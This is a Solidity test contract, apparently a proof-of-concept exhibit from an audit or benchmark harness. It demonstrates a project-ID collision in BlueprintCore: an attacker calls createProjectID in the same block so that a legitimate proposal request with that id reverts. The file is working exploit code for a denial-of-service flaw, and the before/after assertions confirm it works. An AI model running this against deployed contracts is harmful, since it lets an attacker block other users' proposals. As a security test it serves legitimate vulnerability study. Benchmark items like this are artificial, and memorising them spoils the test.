// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_190_L02_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_specific_timing", 1);

        address attacker = vm.addr(0xA11CE);
        _attacker(attacker);

        // Before attack: a fresh legitimate proposal request succeeds
        bytes32 freshId = keccak256("fresh_project_before");
        vm.prank(attacker);
        bool okBefore = _probe(
            "projectIdCollision",
            address(blueprint),
            abi.encodeCall(
                BlueprintCore.createProjectIDAndProposalRequest,
                (freshId, "base64RecParam", "serverURL")
            )
        );
        assertTrue(okBefore, "before probe should succeed");

        // Attack: createProjectID derives id from block.timestamp + sender + chainid
        vm.prank(attacker);
        bytes32 collidedId = blueprint.createProjectID();

        // After attack: fresh legitimate proposal request with the collided id reverts
        vm.prank(attacker);
        bool okAfter = _probe(
            "projectIdCollision",
            address(blueprint),
            abi.encodeCall(
                BlueprintCore.createProjectIDAndProposalRequest,
                (collidedId, "base64RecParam", "serverURL")
            )
        );
        assertFalse(okAfter, "after probe should revert due to projectId collision");
    }
}
